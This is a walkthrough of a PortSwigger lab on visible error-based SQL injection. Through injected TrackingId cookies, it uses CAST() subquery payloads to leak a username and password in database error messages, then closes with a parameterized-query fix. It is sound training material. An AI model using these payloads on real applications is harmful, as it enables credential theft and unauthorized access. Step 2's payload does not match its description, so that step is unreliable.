# Visible Error-Based SQL Injection

**Source:** PortSwigger Web Security Academy
**Difficulty:** Practitioner
**Category:** SQL Injection (Error-Based)

## What this lab is about

A normal, well-built application shows generic errors to users, like "something went wrong" or "invalid request." It deliberately hides technical details, because showing too much is a security risk.

A verbose error message is the opposite, it accidentally spills sensitive technical information: the actual SQL query, internal paths, or in this lab, real data straight out of the database.

We use the `CAST()` function, which converts one data type into another. Here, we force it to convert something incompatible, text into a number, which is impossible, so the database throws an error. That error message ends up containing the actual value it failed to convert, leaking real data straight to us.

## Key payloads used

```sql
' and 1=cast((select 1) as int)--
' and 1=cast((select username from users limit 1)as int)--
' and 1=cast((select password from users limit 1)as int)--
```

## Step 1: confirm verbose errors are on
```sql
TrackingId=xyz'
```
The error that comes back leaks the full SQL query, confirming our input lands inside a single-quoted string.

## Step 2: fix the syntax
```sql
TrackingId=xyz'
```
`--` comments out the extra closing quote the app adds automatically. No more error, query is valid again.

## Step 3: test the CAST structure with a placeholder
```sql
TrackingId=xyz' and 1=cast((select 1) as int)--
```
`1` here is just a placeholder, not real data. `SELECT 1` just gives back the number 1, which gets compared to `1=`. Since both sides match, the condition is true, and this confirms `CAST()` works correctly on a subquery. No error, query runs fine.

## Step 4: try real data, hit a character limit
```sql
TrackingId=' and 1=cast((select username from users)as int)--
```
Swapped the placeholder for real table and column names. This got cut off due to the cookie's character limit, so we removed the fake tracking ID entirely to free up space.

## Step 5: hit a "multiple rows" error, fix it, leak the username
```sql
TrackingId=' and 1=cast((select username from users limit 1)as int)--
```
Without `limit 1`, the subquery returned every username at once, which can't be compared to a single value, so it threw a "more than one row" error. Adding `limit 1` fixed that by returning just one row.

This gave a useful error:
```
invalid input syntax for type integer: "administrator"
```
**Username leaked: `administrator`**

## Step 6: leak the password
```sql
TrackingId=' and 1=cast((select password from users limit 1)as int)--
```
Same structure, just swapped the column name. Error:
```
invalid input syntax for type integer: "2ddjw38jsrhe82nk9lua"
```
**Password leaked: `2ddjw38jsrhe82nk9lua`**

## Step 7: log in

Logged in as `administrator` using the leaked password. Lab solved.

## How it works

- The error message isn't SQL, it's the database printing a plain-English sentence to explain what went wrong, and that sentence happens to include the exact value it tried and failed to convert.
- `CAST()` only throws this kind of error when the conversion is genuinely impossible, like text into a number, which makes it a reliable way to force real data out through the error channel.
- A character limit on the input field can break a longer payload partway through, so freeing up space (like removing a no-longer-needed value) matters just as much as getting the SQL logic right.

## Why this matters

This turns a completely silent, blind SQL injection into one where real data shows up directly in the response, no character-by-character guessing needed. A single well-placed `CAST()` can leak an entire value in one request, far faster than blind techniques.

## Proof

<details>
<summary>Click to view screenshots</summary>

![Confirming verbose errors leak the full SQL query](./screenshots/lab11-vulncheck.png)
![Testing the CAST structure with a placeholder value](./screenshots/lab11-castcheck.png)
![Username leaked through the error message](./screenshots/lab11-username.png)
![Password leaked through the error message](./screenshots/lab11-password.png)
![Lab solved, logged in as administrator](./screenshots/lab11-solved.png)

</details>

## Fix

Parameterized queries, same as every other injection lab. On top of that, applications should never show verbose, detailed error messages to users, generic error messages should be shown instead, with the full technical details logged privately on the server side, not sent back in the response.
